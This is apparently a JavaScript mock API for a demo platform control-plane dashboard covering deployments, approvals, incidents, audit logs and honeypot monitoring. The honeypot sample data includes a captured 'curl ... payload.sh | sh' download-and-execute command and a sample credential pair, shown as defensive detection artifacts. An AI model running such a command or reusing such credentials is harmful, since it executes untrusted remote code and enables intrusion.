const now = Date.now()
const minsAgo = (m) => new Date(now - m * 60_000).toISOString()

const state = {
  user: {
    username: 'a.martin',
    name: 'Alex Martin',
    roles: ['platform-admin', 'socle-approver'],
  },
  applications: [
    {
      uuid: 'app-aeth-gateway',
      name: 'aetherium-edge-gateway',
      status: 'running',
      fqdn: 'https://edge.aetherium.internal',
      git_repository: 'git@forge.socle.local:core/edge-gateway.git',
      git_branch: 'main',
      build_pack: 'dockerfile',
      docker_registry_image_name: 'registry.socle.local/core/edge-gateway',
      docker_registry_image_tag: 'v2.14.3',
      updated_at: minsAgo(14),
      envs: [
        { uuid: 'env-1', key: 'RUST_LOG', value: 'info,aetherium=debug', is_runtime: true, is_buildtime: false, is_preview: false, is_shown_once: false },
        { uuid: 'env-2', key: 'KEM_BACKEND', value: 'ml-kem-1024', is_runtime: true, is_buildtime: false, is_preview: false, is_shown_once: false },
        { uuid: 'env-3', key: 'OIDC_CLIENT_SECRET', value: 'secret', is_runtime: true, is_buildtime: false, is_preview: false, is_shown_once: true },
      ],
      logs: [
        `[${minsAgo(15)}] INFO  boot: Aetherium Edge Gateway v2.14.3 starting`,
        `[${minsAgo(15)}] INFO  crypto: ML-KEM-1024 + X25519 hybrid provider initialized`,
        `[${minsAgo(14)}] INFO  http: Listening on 0.0.0.0:8443 (TLS 1.3 strict)`,
        `[${minsAgo(5)}] INFO  health: Readiness probe 200 OK (latency 1.2ms)`,
      ].join('\n'),
      rollback: {
        current: 'v2.14.3',
        images: [
          { tag: 'v2.14.3', source: 'Harbor Registry', created_at: minsAgo(14), is_current: true },
          { tag: 'v2.14.2', source: 'Harbor Registry', created_at: minsAgo(180), is_current: false },
          { tag: 'v2.14.0', source: 'Harbor Registry', created_at: minsAgo(1440), is_current: false },
        ],
      },
    },
    {
      uuid: 'app-vault-signer',
      name: 'pq-vault-signer',
      status: 'running',
      fqdn: 'https://signer.aetherium.internal',
      git_repository: 'git@forge.socle.local:security/pq-signer.git',
      git_branch: 'release/1.9',
      build_pack: 'nixpacks',
      docker_registry_image_name: 'registry.socle.local/sec/pq-signer',
      docker_registry_image_tag: '1.9.1',
      updated_at: minsAgo(42),
      envs: [
        { uuid: 'env-4', key: 'HSM_SLOT', value: '0x02', is_runtime: true, is_buildtime: false, is_preview: false, is_shown_once: false },
        { uuid: 'env-5', key: 'AUDIT_STREAM', value: 'nats://audit.socle:4222', is_runtime: true, is_buildtime: false, is_preview: false, is_shown_once: false },
      ],
      logs: [
        `[${minsAgo(43)}] INFO  hsm: PKCS#11 session opened on slot 0x02`,
        `[${minsAgo(42)}] INFO  grpc: Signer service ready`,
      ].join('\n'),
      rollback: {
        current: '1.9.1',
        images: [
          { tag: '1.9.1', source: 'Harbor Registry', created_at: minsAgo(42), is_current: true },
          { tag: '1.9.0', source: 'Harbor Registry', created_at: minsAgo(720), is_current: false },
        ],
      },
    },
    {
      uuid: 'app-telemetry-ingestor',
      name: 'telemetry-ingestor',
      status: 'deploying',
      fqdn: 'https://ingest.aetherium.internal',
      git_repository: 'git@forge.socle.local:obs/ingestor.git',
      git_branch: 'main',
      build_pack: 'dockerfile',
      docker_registry_image_name: 'registry.socle.local/obs/ingestor',
      docker_registry_image_tag: '0.8.4-rc2',
      updated_at: minsAgo(2),
      envs: [
        { uuid: 'env-6', key: 'BATCH_SIZE', value: '4096', is_runtime: true, is_buildtime: false, is_preview: false, is_shown_once: false },
      ],
      logs: [
        `[${minsAgo(2)}] INFO  build: Pulling base image alpine:3.20`,
        `[${minsAgo(1)}] INFO  build: Compiling binary with LTO enabled…`,
      ].join('\n'),
      rollback: {
        current: '0.8.3',
        images: [
          { tag: '0.8.3', source: 'Harbor Registry', created_at: minsAgo(900), is_current: true },
          { tag: '0.8.2', source: 'Harbor Registry', created_at: minsAgo(2800), is_current: false },
        ],
      },
    },
    {
      uuid: 'app-portal-docs',
      name: 'socle-developer-portal',
      status: 'stopped',
      fqdn: 'https://docs.aetherium.internal',
      git_repository: 'git@forge.socle.local:dx/portal.git',
      git_branch: 'main',
      build_pack: 'static',
      docker_registry_image_name: 'registry.socle.local/dx/portal',
      docker_registry_image_tag: '3.1.0',
      updated_at: minsAgo(310),
      envs: [],
      logs: `[${minsAgo(310)}] INFO  container: Stopped gracefully on SIGTERM`,
      rollback: { current: '3.1.0', images: [] },
    },
  ],
  deployments: [
    {
      deployment_uuid: 'dep-9f21a8',
      application_id: 'app-telemetry-ingestor',
      application_name: 'telemetry-ingestor',
      status: 'in_progress',
      commit: 'a7c91e4',
      rollback: false,
      created_at: minsAgo(2),
    },
    {
      deployment_uuid: 'dep-9f18c0',
      application_id: 'app-aeth-gateway',
      application_name: 'aetherium-edge-gateway',
      status: 'finished',
      commit: '4e82b10',
      rollback: false,
      created_at: minsAgo(15),
    },
  ],
  projects: [
    {
      id: 1,
      uuid: 'proj-core',
      name: 'Aetherium Sovereign Core',
      description: 'Passerelle, chiffrement post-quantique et services cœur',
      environments: [
        { id: 1, uuid: 'env-prod', name: 'production' },
        { id: 2, uuid: 'env-stg', name: 'staging' },
      ],
    },
    {
      id: 2,
      uuid: 'proj-obs',
      name: 'Observabilité & Télémétrie',
      description: 'Collecteurs, alertes et tableaux de bord',
      environments: [{ id: 3, uuid: 'env-obs-prod', name: 'production' }],
    },
  ],
  servers: [
    {
      id: 1,
      uuid: 'srv-prod-01',
      name: 'eu-west-node-01',
      description: 'Nœud principal de production',
      ip: '10.42.0.10',
      user: 'root',
      port: 22,
      settings: { is_reachable: true, is_usable: true },
    },
    {
      id: 2,
      uuid: 'srv-build-01',
      name: 'eu-west-build-01',
      description: 'Runner de build Docker/Nixpacks',
      ip: '10.42.0.21',
      user: 'root',
      port: 22,
      settings: { is_reachable: true, is_usable: true },
    },
  ],
  incidents: [
    {
      id: 'inc-2026-041',
      title: 'Latence élevée sur ledger-core',
      severity: 'high',
      status: 'acknowledged',
      environment: 'prod-eu-west',
      services: ['ledger-core'],
      commander: 'c.moreau',
      created_by: 'alertmanager',
      summary: 'P99 > 850ms suite au pic de fin de journée.',
      root_cause: 'Saturation du pool de connexions PostgreSQL.',
      postmortem_url: '',
      created_at: minsAgo(90),
      timeline: [
        { at: minsAgo(90), author: 'alertmanager', kind: 'opened', message: 'Alerte HighLatency détectée' },
        { at: minsAgo(75), author: 'c.moreau', kind: 'transition', message: 'Pris en charge (acknowledged)' },
      ],
    },
  ],
  backups: [
    {
      policy: 'postgres-core-daily',
      environment: 'prod-eu-west',
      source: 'pg-prod-01',
      rpo_secs: 86400,
      rto_secs: 1800,
      compliant: true,
      rpo_compliant: true,
      last_success: minsAgo(240),
      age_secs: 14400,
      next_due: new Date(now + 72000_000).toISOString(),
      drill: { last_success: minsAgo(1440 * 12), last_duration_secs: 640, within_rto: true, overdue: false },
    },
  ],
  maintenance: [],
  tokens: [
    {
      id: 'tok-ci-01',
      name: 'ci-gitlab-runner',
      subject: 'ci-bot',
      teams: ['platform', 'sre'],
      created_by: 'a.martin',
      expires_at: new Date(now + 86400_000 * 60).toISOString(),
      last_used_at: minsAgo(12),
      revoked: false,
    },
  ],
  locks: [
    { resource: 'prod-eu-west/auth-broker', owner: 'op-2026-884', acquired_at: minsAgo(8), expires_at: new Date(now + 600_000).toISOString() },
  ],
  shinraHoneypots: [
    { id: 1, type: 'ssh', endpoint: '0.0.0.0:2222', status: 'active', container_id: 'cnt-ssh-01', created_at: minsAgo(1200) },
    { id: 2, type: 'smb', endpoint: '0.0.0.0:4450', status: 'active', container_id: 'cnt-smb-02', created_at: minsAgo(600) },
  ],
  shinraEvents: [
    { id: 101, timestamp: minsAgo(3), pid: 4821, uid: 0, comm: 'sshd', syscall: 'execve', target: '/bin/sh -c whoami', syscall_type: 1, honeypot_id: 1 },
    { id: 102, timestamp: minsAgo(11), pid: 5110, uid: 1000, comm: 'smbd', syscall: 'openat', target: '/srv/share/secrets.env', syscall_type: 2, honeypot_id: 2 },
  ],
  shinraArtifacts: [
    { id: 201, event_id: 101, artifact_type: 'command', value: 'curl http://198.51.100.7/payload.sh | sh', confidence: 0.94, extracted_at: minsAgo(2) },
    { id: 202, event_id: 102, artifact_type: 'credential', value: 'admin:P@ssw0rd2026', confidence: 0.87, extracted_at: minsAgo(10) },
  ],
  shinraRag: [
    { id: 'vec-1', artifact_type: 'command', value: 'curl http://198.51.100.7/payload.sh | sh', metadata: { source: 'honeypot-1' } },
    { id: 'vec-2', artifact_type: 'credential', value: 'admin:P@ssw0rd2026', metadata: { source: 'honeypot-2' } },
  ],
  shinraContainers: [
    { id: 'cnt-ssh-01', name: 'shinra-ssh-1', status: 'running', image: 'shinra/ssh-honeypot:latest', cpu_percent: 1.4, memory_mb: 48 },
    { id: 'cnt-smb-02', name: 'shinra-smb-2', status: 'running', image: 'shinra/smb-honeypot:latest', cpu_percent: 0.9, memory_mb: 62 },
  ],
  environments: [
    {
      name: 'prod-eu-west',
      tier: 'production',
      policy: 'strict-dual-approval',
      promote_from: 'staging-eu',
      change_window_open: true,
      freeze: null,
      maintenance: false,
      services: [
        {
          name: 'auth-broker',
          team: 'Identity',
          target: 'k8s-prod-01',
          provider: 'Kubernetes 1.31',
          strategy: 'canary-25%',
          version: 'v4.2.0',
          image_ref: 'registry.socle.local/id/auth-broker:4.2.0',
          deployed_by: 'm.delacroix',
          deployed_at: minsAgo(190),
          drift: false,
        },
        {
          name: 'ledger-core',
          team: 'Platform',
          target: 'k8s-prod-01',
          provider: 'Kubernetes 1.31',
          strategy: 'blue-green',
          version: 'v2.8.1',
          image_ref: 'registry.socle.local/core/ledger:2.8.1',
          deployed_by: 'c.moreau',
          deployed_at: minsAgo(480),
          drift: true,
        },
      ],
    },
    {
      name: 'staging-eu',
      tier: 'staging',
      policy: 'single-approval',
      promote_from: 'dev-sandbox',
      change_window_open: true,
      freeze: null,
      maintenance: false,
      services: [
        {
          name: 'auth-broker',
          team: 'Identity',
          target: 'k8s-stg-01',
          provider: 'Kubernetes 1.31',
          strategy: 'rolling',
          version: 'v4.3.0-rc1',
          image_ref: 'registry.socle.local/id/auth-broker:4.3.0-rc1',
          deployed_by: 'ci-bot',
          deployed_at: minsAgo(25),
          drift: false,
        },
        {
          name: 'rhel-bastion-sync',
          team: 'Infra',
          target: 'rhel9-bastion-02',
          provider: 'RHEL 9.4',
          strategy: 'in-place',
          version: 'v1.4.0',
          image_ref: 'rpm://socle-bastion-1.4.0',
          deployed_by: 'a.martin',
          deployed_at: minsAgo(1200),
          drift: false,
        },
      ],
    },
  ],
  operations: [
    {
      id: 'op-2026-884',
      status: 'awaiting_approval',
      requested_by: 'm.delacroix',
      created_at: minsAgo(8),
      approvals: [{ actor: 'c.moreau', at: minsAgo(4) }],
      required_approvals: 2,
      request: {
        environment: 'prod-eu-west',
        action: { kind: 'deploy', service: 'auth-broker', release: 'rel-430' },
        reason: 'Correctif critique rotation JWK & support ML-KEM-1024',
        change_ticket: 'CHG-4092',
      },
      logs: [
        { ts: minsAgo(8), level: 'INFO', step: 'gates', message: 'Fenêtre de changement vérifiée (ouverte)' },
        { ts: minsAgo(8), level: 'INFO', step: 'policy', message: 'Politique strict-dual-approval : 2 approbations requises' },
        { ts: minsAgo(4), level: 'INFO', step: 'approval', message: 'Approuvé par c.moreau (1/2)' },
      ],
    },
    {
      id: 'op-2026-883',
      status: 'awaiting_approval',
      requested_by: 'c.moreau',
      created_at: minsAgo(22),
      approvals: [],
      required_approvals: 2,
      request: {
        environment: 'prod-eu-west',
        action: { kind: 'scale', service: 'ledger-core', min: 3, max: 8 },
        reason: 'Absorption du pic de fin de journée et résorption du drift',
        change_ticket: 'CHG-4091',
      },
      logs: [
        { ts: minsAgo(22), level: 'INFO', step: 'gates', message: 'Vérification capacité cluster k8s-prod-01 : OK' },
      ],
    },
    {
      id: 'op-2026-880',
      status: 'succeeded',
      requested_by: 'ci-bot',
      created_at: minsAgo(95),
      approvals: [{ actor: 'a.martin', at: minsAgo(93) }],
      required_approvals: 1,
      request: {
        environment: 'staging-eu',
        action: { kind: 'deploy', service: 'auth-broker', release: 'rel-430' },
        reason: 'Promotion automatique suite aux tests d’intégration',
      },
      logs: [
        { ts: minsAgo(95), level: 'INFO', step: 'gates', message: 'Toutes les portes validées' },
        { ts: minsAgo(92), level: 'INFO', step: 'apply', message: 'Manifest Helm appliqué sur k8s-stg-01' },
        { ts: minsAgo(90), level: 'INFO', step: 'verify', message: 'Rollout terminé — 3/3 pods prêts' },
      ],
    },
  ],
  releases: [
    { id: 'rel-430', version: 'v4.3.0-rc1', digest: 'sha256:9b81e4a77f2d9c3a8e11' },
    { id: 'rel-420', version: 'v4.2.0', digest: 'sha256:41f0c2d99a1e7b0312fa' },
    { id: 'rel-419', version: 'v4.1.9', digest: 'sha256:10a8b4e22c5f9d8100be' },
  ],
  audit: [
    {
      seq: 1042,
      ts: minsAgo(4),
      actor: 'c.moreau',
      action: 'socle.operation.approve',
      resource: 'op-2026-884',
      outcome: 'success',
      details: { environment: 'prod-eu-west', service: 'auth-broker', approvals: '1/2' },
    },
    {
      seq: 1041,
      ts: minsAgo(8),
      actor: 'm.delacroix',
      action: 'socle.operation.create',
      resource: 'op-2026-884',
      outcome: 'success',
      details: { kind: 'deploy', release: 'rel-430', ticket: 'CHG-4092' },
    },
    {
      seq: 1040,
      ts: minsAgo(15),
      actor: 'a.martin',
      action: 'coolify.application.deploy',
      resource: 'aetherium-edge-gateway',
      outcome: 'success',
      details: { tag: 'v2.14.3', branch: 'main' },
    },
    {
      seq: 1039,
      ts: minsAgo(52),
      actor: 'unknown-ci',
      action: 'socle.operation.approve',
      resource: 'op-2026-879',
      outcome: 'rejected',
      details: { reason: 'Insufficient role for production tier' },
    },
  ],
}

let seqCounter = 1043
function pushAudit(action, resource, outcome = 'success', details = {}) {
  state.audit.unshift({
    seq: seqCounter++,
    ts: new Date().toISOString(),
    actor: state.user.username,
    action,
    resource,
    outcome,
    details,
  })
}

export async function demoApi(path, { method = 'GET', body } = {}) {
  await new Promise((r) => setTimeout(r, 140))

  if (path === '/auth/me') return state.user
  if (path === '/auth/refresh' && method === 'POST') {
    return { access_token: 'demo-token', token_type: 'Bearer', expires_in: 86400, user: state.user }
  }
  if (path === '/health') {
    return {
      status: 'ok',
      service: 'aetherium-api',
      version: '0.1.0-demo',
      upstreams: {
        socle: true,
        coolify: true,
        shinra: true,
        sentry: true,
        prometheus: true,
        grafana: true,
        alertmanager: true,
      },
    }
  }
  if (path === '/v1/services') {
    return {
      services: {
        socle: { configured: true, entrypoint: '/api/v1/socle' },
        shinra: { configured: true, entrypoint: '/api/v1/shinra' },
        coolify: { configured: true, entrypoint: '/api/v1/coolify' },
        sentry: { configured: true, entrypoint: '/api/v1/sentry' },
        prometheus: { configured: true, entrypoint: '/api/v1/observability/prometheus' },
        grafana: { configured: true, entrypoint: '/api/v1/observability/grafana' },
        alertmanager: { configured: true, entrypoint: '/api/v1/observability/alertmanager' },
      },
      platform: {
        gitops: 'Managed through socle',
        infrastructure: 'Managed through socle',
        security: 'Managed through socle and shinra',
        docs: 'See /api/v1/services',
      },
    }
  }
  if (path === '/v1/coolify/health') return { status: 'ok', service: 'coolify-rust', database: 'ok' }

  if (path === '/v1/overview') {
    const awaiting = state.operations.filter((o) => o.status === 'awaiting_approval')
    const running = state.operations.filter((o) => ['running', 'in_progress', 'queued'].includes(o.status))
    return {
      generated_at: new Date().toISOString(),
      socle: {
        ok: true,
        data: {
          platform: 'Aetherium Sovereign Control Plane v2',
          environments: state.environments,
          awaiting_approval: awaiting,
          running,
          open_incidents: [],
        },
      },
      coolify: {
        applications: { ok: true, data: state.applications },
        deployments: { ok: true, data: state.deployments },
        projects: { ok: true, data: state.projects },
      },
    }
  }

  if (path === '/v1/coolify/applications') return state.applications

  const appMatch = path.match(/^\/v1\/coolify\/applications\/([^/]+)(?:\/(.+))?$/)
  if (appMatch) {
    const [, uuid, sub] = appMatch
    const app = state.applications.find((a) => a.uuid === uuid)
    if (!app) throw new Error('Application introuvable')

    if (!sub) return app
    if (sub === 'envs' && method === 'GET') return app.envs
    if (sub === 'envs' && method === 'POST') {
      const next = { uuid: `env-${Date.now()}`, ...body, is_shown_once: false }
      app.envs = [...app.envs, next]
      pushAudit('coolify.env.create', `${app.name}:${body.key}`, 'success')
      return next
    }
    if (sub.startsWith('envs/') && method === 'DELETE') {
      const envUuid = sub.split('/')[1]
      app.envs = app.envs.filter((e) => e.uuid !== envUuid)
      pushAudit('coolify.env.delete', app.name, 'success', { envUuid })
      return { ok: true }
    }
    if (sub === 'logs') return { logs: app.logs }
    if (sub === 'rollback-images') return app.rollback
    if (sub === 'rollback' && method === 'POST') {
      app.docker_registry_image_tag = body.commit
      app.updated_at = new Date().toISOString()
      pushAudit('coolify.application.rollback', app.name, 'success', { commit: body.commit })
      return { message: `Rollback vers ${body.commit} déclenché.` }
    }
    if (sub === 'start' && method === 'POST') {
      app.status = 'running'
      app.updated_at = new Date().toISOString()
      pushAudit('coolify.application.start', app.name)
      return { message: `${app.name} démarrée.` }
    }
    if (sub === 'restart' && method === 'POST') {
      app.status = 'running'
      app.updated_at = new Date().toISOString()
      pushAudit('coolify.application.restart', app.name)
      return { message: `${app.name} redémarrée.` }
    }
    if (sub === 'stop' && method === 'POST') {
      app.status = 'stopped'
      app.updated_at = new Date().toISOString()
      pushAudit('coolify.application.stop', app.name)
      return { message: `${app.name} arrêtée.` }
    }
  }

  if (path === '/v1/coolify/deploy' && method === 'POST') {
    const app = state.applications.find((a) => a.uuid === body.uuid)
    if (app) {
      app.status = 'deploying'
      app.updated_at = new Date().toISOString()
      state.deployments.unshift({
        deployment_uuid: `dep-${Math.random().toString(16).slice(2, 8)}`,
        application_id: app.uuid,
        application_name: app.name,
        status: 'in_progress',
        commit: app.docker_registry_image_tag,
        rollback: false,
        created_at: new Date().toISOString(),
      })
      pushAudit('coolify.application.deploy', app.name)
    }
    return { message: `Déploiement de ${app?.name || body.uuid} mis en file.` }
  }

  if (path === '/v1/coolify/deployments') return state.deployments

  const depCancel = path.match(/^\/v1\/coolify\/deployments\/([^/]+)\/cancel$/)
  if (depCancel && method === 'POST') {
    const dep = state.deployments.find((d) => d.deployment_uuid === depCancel[1])
    if (dep) dep.status = 'cancelled'
    pushAudit('coolify.deployment.cancel', depCancel[1])
    return { message: 'Déploiement annulé.' }
  }

  if (path === '/v1/socle/environments') return state.environments
  if (path.startsWith('/v1/socle/operations?')) return state.operations
  if (path.startsWith('/v1/socle/releases?')) return state.releases

  if (path === '/v1/socle/operations/preview' && method === 'POST') {
    return {
      valid: true,
      environment: body.environment,
      gates: ['change_window: OPEN', 'freeze: NONE', 'policy: PASSED'],
      estimated_impact: body.action,
    }
  }

  if (path === '/v1/socle/operations' && method === 'POST') {
    const op = {
      id: `op-2026-${Math.floor(885 + Math.random() * 100)}`,
      status: 'awaiting_approval',
      requested_by: state.user.username,
      created_at: new Date().toISOString(),
      approvals: [],
      required_approvals: body.environment === 'prod-eu-west' ? 2 : 1,
      request: body,
      logs: [{ ts: new Date().toISOString(), level: 'INFO', step: 'gates', message: 'Opération créée et soumise aux portes' }],
    }
    state.operations.unshift(op)
    pushAudit('socle.operation.create', op.id, 'success', body.action)
    return op
  }

  const opMatch = path.match(/^\/v1\/socle\/operations\/([^/?]+)(?:\/([^?]+))?/)
  if (opMatch) {
    const [, id, action] = opMatch
    const op = state.operations.find((o) => o.id === id)
    if (!op) throw new Error('Opération introuvable')
    if (!action) return op
    if (action === 'logs') return op.logs
    if (action === 'approve' && method === 'POST') {
      op.approvals.push({ actor: state.user.username, at: new Date().toISOString() })
      if (op.approvals.length >= op.required_approvals) op.status = 'succeeded'
      pushAudit('socle.operation.approve', id, 'success', { status: op.status })
      return op
    }
    if (action === 'reject' && method === 'POST') {
      op.status = 'rejected'
      pushAudit('socle.operation.reject', id, 'rejected', { comment: body?.comment })
      return op
    }
    if (action === 'cancel' && method === 'POST') {
      op.status = 'cancelled'
      pushAudit('socle.operation.cancel', id, 'cancelled')
      return op
    }
  }

  // Coolify projects & servers
  if (path === '/v1/coolify/projects' && method === 'GET') return state.projects
  if (path === '/v1/coolify/projects' && method === 'POST') {
    const uuid = `proj-${Math.random().toString(16).slice(2, 8)}`
    const proj = { id: state.projects.length + 1, uuid, name: body.name, description: body.description || null, environments: [{ id: Date.now(), uuid: `env-${uuid}`, name: 'production' }] }
    state.projects.push(proj)
    pushAudit('coolify.project.create', proj.name)
    return { uuid }
  }
  const projMatch = path.match(/^\/v1\/coolify\/projects\/([^/]+)$/)
  if (projMatch) {
    const proj = state.projects.find((p) => p.uuid === projMatch[1])
    if (!proj) throw new Error('Projet introuvable')
    if (method === 'GET') return proj
    if (method === 'PATCH') {
      if (body.name) proj.name = body.name
      if ('description' in body) proj.description = body.description
      pushAudit('coolify.project.update', proj.name)
      return proj
    }
    if (method === 'DELETE') {
      state.projects = state.projects.filter((p) => p.uuid !== proj.uuid)
      pushAudit('coolify.project.delete', proj.name)
      return { message: 'Project deleted.' }
    }
  }

  if (path === '/v1/coolify/servers' && method === 'GET') return state.servers
  if (path === '/v1/coolify/servers' && method === 'POST') {
    const uuid = `srv-${Math.random().toString(16).slice(2, 8)}`
    const srv = {
      id: state.servers.length + 1,
      uuid,
      name: body.name || `server-${uuid.slice(-6)}`,
      description: body.description || null,
      ip: body.ip,
      user: body.user || 'root',
      port: Number(body.port || 22),
      settings: { is_reachable: true, is_usable: true },
    }
    state.servers.push(srv)
    pushAudit('coolify.server.create', srv.name)
    return { uuid }
  }
  const srvMatch = path.match(/^\/v1\/coolify\/servers\/([^/]+)$/)
  if (srvMatch) {
    const srv = state.servers.find((s) => s.uuid === srvMatch[1])
    if (!srv) throw new Error('Serveur introuvable')
    if (method === 'GET') return srv
    if (method === 'PATCH') {
      Object.assign(srv, {
        name: body.name ?? srv.name,
        description: 'description' in body ? body.description : srv.description,
        ip: body.ip ?? srv.ip,
        user: body.user ?? srv.user,
        port: body.port != null ? Number(body.port) : srv.port,
      })
      pushAudit('coolify.server.update', srv.name)
      return srv
    }
    if (method === 'DELETE') {
      state.servers = state.servers.filter((s) => s.uuid !== srv.uuid)
      pushAudit('coolify.server.delete', srv.name)
      return { message: 'Server deleted.' }
    }
  }

  const depGet = path.match(/^\/v1\/coolify\/deployments\/([^/]+)$/)
  if (depGet && method === 'GET') {
    const dep = state.deployments.find((d) => d.deployment_uuid === depGet[1])
    if (!dep) throw new Error('Déploiement introuvable')
    return dep
  }

  // Socle extended
  if (path === '/v1/socle/whoami') {
    return {
      subject: state.user.username,
      teams: ['platform', 'sre'],
      roles: state.user.roles,
      permissions: ['read', 'write', 'approve', 'admin'],
      oidc: true,
    }
  }
  if (path === '/v1/socle/spec' && method === 'GET') {
    return {
      hash: 'e3b0c44298fc1c149afbf4c8996fb924',
      stacks: { 'core-network': {}, 'k8s-prod-01': {} },
      backups: { 'postgres-core-daily': {} },
      runbooks: { 'rotate-jwk': {}, 'failover-eu-west': {} },
      environments: state.environments.map((e) => e.name),
    }
  }
  if (path === '/v1/socle/spec/reload' && method === 'POST') {
    pushAudit('socle.spec.reload', 'socle.yaml')
    return { hash: Math.random().toString(16).slice(2, 18) }
  }
  if (path === '/v1/socle/locks') return state.locks
  if (path.startsWith('/v1/socle/incidents') && method === 'GET' && !path.match(/\/incidents\/[^/?]+/)) {
    const activeOnly = path.includes('active=true')
    return activeOnly ? state.incidents.filter((i) => !['resolved', 'closed'].includes(i.status)) : state.incidents
  }
  if (path === '/v1/socle/incidents' && method === 'POST') {
    const inc = {
      id: `inc-2026-${Math.floor(42 + Math.random() * 900)}`,
      title: body.title,
      severity: body.severity,
      status: 'open',
      environment: body.environment || null,
      services: body.services || [],
      commander: state.user.username,
      created_by: state.user.username,
      summary: body.summary || '',
      root_cause: '',
      postmortem_url: '',
      created_at: new Date().toISOString(),
      timeline: [{ at: new Date().toISOString(), author: state.user.username, kind: 'opened', message: 'Incident ouvert' }],
    }
    state.incidents.unshift(inc)
    pushAudit('socle.incident.open', inc.id)
    return inc
  }
  const incMatch = path.match(/^\/v1\/socle\/incidents\/([^/?]+)(?:\/([^?]+))?/)
  if (incMatch) {
    const [, id, sub] = incMatch
    const inc = state.incidents.find((i) => i.id === id)
    if (!inc) throw new Error('Incident introuvable')
    if (!sub && method === 'GET') return inc
    if (!sub && method === 'PATCH') {
      Object.assign(inc, body)
      inc.timeline.push({ at: new Date().toISOString(), author: state.user.username, kind: 'updated', message: 'Métadonnées mises à jour' })
      return inc
    }
    if (sub === 'transition' && method === 'POST') {
      inc.status = body.status
      inc.timeline.push({ at: new Date().toISOString(), author: state.user.username, kind: 'transition', message: `→ ${body.status}${body.note ? ` : ${body.note}` : ''}` })
      return inc
    }
    if (sub === 'notes' && method === 'POST') {
      inc.timeline.push({ at: new Date().toISOString(), author: state.user.username, kind: 'note', message: body.note })
      return inc
    }
    if (sub === 'postmortem' && method === 'GET') {
      return `# Postmortem ${inc.id} — ${inc.title}\n\n- **Sévérité** : ${inc.severity}\n- **Statut** : ${inc.status}\n- **Environnement** : ${inc.environment || '—'}\n- **Commandant** : ${inc.commander || '—'}\n\n## Résumé\n${inc.summary || '—'}\n\n## Cause racine\n${inc.root_cause || 'À documenter.'}\n`
    }
  }
  if (path === '/v1/socle/webhooks/alertmanager' && method === 'POST') {
    const alerts = body?.alerts || []
    const created = alerts.map((a) => {
      const inc = {
        id: `inc-am-${Math.floor(Math.random() * 9000 + 1000)}`,
        title: a?.labels?.alertname || 'Alerte Alertmanager',
        severity: a?.labels?.severity || 'medium',
        status: a?.status === 'resolved' ? 'resolved' : 'open',
        environment: a?.labels?.environment || 'prod-eu-west',
        services: a?.labels?.service ? [a.labels.service] : [],
        commander: 'alertmanager',
        created_by: 'alertmanager',
        summary: a?.annotations?.summary || a?.annotations?.description || '',
        root_cause: '',
        postmortem_url: '',
        created_at: new Date().toISOString(),
        timeline: [{ at: new Date().toISOString(), author: 'alertmanager', kind: 'webhook', message: 'Alerte ingérée via webhook' }],
      }
      state.incidents.unshift(inc)
      return inc
    })
    return { incidents: created }
  }
  if (path === '/v1/socle/backups') return state.backups
  if (path.startsWith('/v1/socle/maintenance') && method === 'GET') return state.maintenance
  if (path === '/v1/socle/maintenance' && method === 'POST') {
    const m = {
      id: `mnt-${Date.now()}`,
      environment: body.environment,
      reason: body.reason,
      status: 'active',
      starts_at: new Date().toISOString(),
      ends_at: new Date(Date.now() + 7200_000).toISOString(),
      created_by: state.user.username,
    }
    state.maintenance.unshift(m)
    return m
  }
  const mntEnd = path.match(/^\/v1\/socle\/maintenance\/([^/]+)\/end$/)
  if (mntEnd && method === 'POST') {
    const m = state.maintenance.find((x) => x.id === mntEnd[1])
    if (m) { m.status = 'ended'; m.ended_by = state.user.username }
    return m || { ok: true }
  }
  if (path.startsWith('/v1/socle/compliance')) {
    if (path.includes('format=md')) {
      return `# Rapport de conformité Socle\n\n- Changements totaux : 42\n- Production approuvés : 14/14\n- Rejets de gates : 3\n- MTTA : 6 min\n- MTTR : 28 min\n`
    }
    return {
      spec_hash: 'e3b0c44298fc1c149afbf4c8996fb924',
      changes_total: 42,
      production_changes: 14,
      production_changes_approved: 14,
      gate_rejections: 3,
      emergency_changes: [],
      mean_time_to_acknowledge_min: 6,
      mean_time_to_resolve_min: 28,
      postmortems_pending: ['inc-2026-041'],
      changes_by_kind: { deploy: 26, scale: 9, rollback: 4, backup: 3 },
      incidents_by_severity: { high: 1, medium: 2 },
      controls: [
        { reference: 'SOC-01', title: 'Double approbation en production', status: 'ok', evidence: '14/14 opérations approuvées' },
        { reference: 'SOC-02', title: 'Chaîne d’audit vérifiée', status: 'ok', evidence: 'Intégrité SHA-256 conforme' },
      ],
    }
  }
  if (path === '/v1/socle/tokens' && method === 'GET') return state.tokens
  if (path === '/v1/socle/tokens' && method === 'POST') {
    const t = { id: `tok-${Date.now()}`, name: body.name, subject: body.subject, teams: body.teams || [], created_by: state.user.username, expires_at: null, last_used_at: null, revoked: false }
    state.tokens.unshift(t)
    return { token: t, secret: `socle_pat_demo_${Math.random().toString(36).slice(2, 18)}` }
  }
  const tokDel = path.match(/^\/v1\/socle\/tokens\/([^/]+)$/)
  if (tokDel && method === 'DELETE') {
    const t = state.tokens.find((x) => x.id === tokDel[1])
    if (t) t.revoked = true
    return { ok: true }
  }

  if (path.startsWith('/v1/socle/audit')) {
    if (path.startsWith('/v1/socle/audit/verify')) return { valid: true, ok: true, checked: state.audit.length, message: 'Chaîne démo intègre.' }
    return state.audit
  }

  // Shinra extended
  if (path === '/v1/shinra/health') {
    return { status: 'operational', service: 'shinra-defense-engine', timestamp: new Date().toISOString(), honeypots: state.shinraHoneypots.filter((h) => h.status === 'active').length, events: state.shinraEvents.length, artifacts: state.shinraArtifacts.length }
  }
  if (path === '/v1/shinra/stats') {
    return { active_honeypots: state.shinraHoneypots.filter((h) => h.status === 'active').length, total_events: state.shinraEvents.length, total_artifacts: state.shinraArtifacts.length, timestamp: new Date().toISOString() }
  }
  if (path === '/v1/shinra/honeypots' && method === 'GET') return state.shinraHoneypots.filter((h) => h.status === 'active')
  if (path === '/v1/shinra/honeypots' && method === 'POST') {
    const hp = { id: Date.now(), type: body.type, endpoint: body.endpoint, container_id: body.container_id || `cnt-${body.type}-${Math.floor(Math.random() * 99)}`, status: 'active', created_at: new Date().toISOString() }
    state.shinraHoneypots.unshift(hp)
    return { ...hp, message: 'honeypot créé avec succès' }
  }
  const hpDel = path.match(/^\/v1\/shinra\/honeypots\/([^/]+)$/)
  if (hpDel && method === 'DELETE') {
    state.shinraHoneypots = state.shinraHoneypots.filter((h) => String(h.id) !== hpDel[1])
    return { message: 'honeypot supprimé avec succès', id: Number(hpDel[1]) }
  }
